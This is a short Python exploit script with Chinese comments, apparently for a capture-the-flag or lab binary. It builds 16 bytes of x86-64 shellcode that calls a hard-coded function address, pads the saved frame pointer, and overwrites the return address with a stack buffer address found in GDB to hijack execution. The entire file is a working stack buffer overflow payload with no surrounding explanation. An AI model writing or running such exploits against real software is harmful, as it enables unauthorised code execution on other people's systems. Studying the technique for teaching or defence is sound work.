#!/usr/bin/env python3
import sys
import struct

def p64(x):
    return struct.pack("<Q", x)

# shellcode:
# push 4
# pop rdi
# 构造 eax = 0x401a87
# call rax

shellcode = bytes.fromhex(
    "6a 04"          # push 4
    "5f"             # pop rdi
    "31 c0"          # xor eax, eax
    "b0 40"          # mov al, 0x40
    "c1 e0 10"       # shl eax, 16
    "b4 1a"          # mov ah, 0x1a
    "b0 87"          # mov al, 0x87
    "ff d0"          # call rax
)

# 缓冲区地址：GDB 中测得的地址
BUFFER_ADDR = 0x721000800fd0

# 缓冲区长度为 16 字节
assert len(shellcode) == 16

payload = shellcode

# 保存的 rbp：放置 ret 指令
payload += b"\xc3" + b"A" * 7

# 覆盖返回地址，使程序跳转到栈上的 shellcode
payload += p64(BUFFER_ADDR)

sys.stdout.buffer.write(payload)
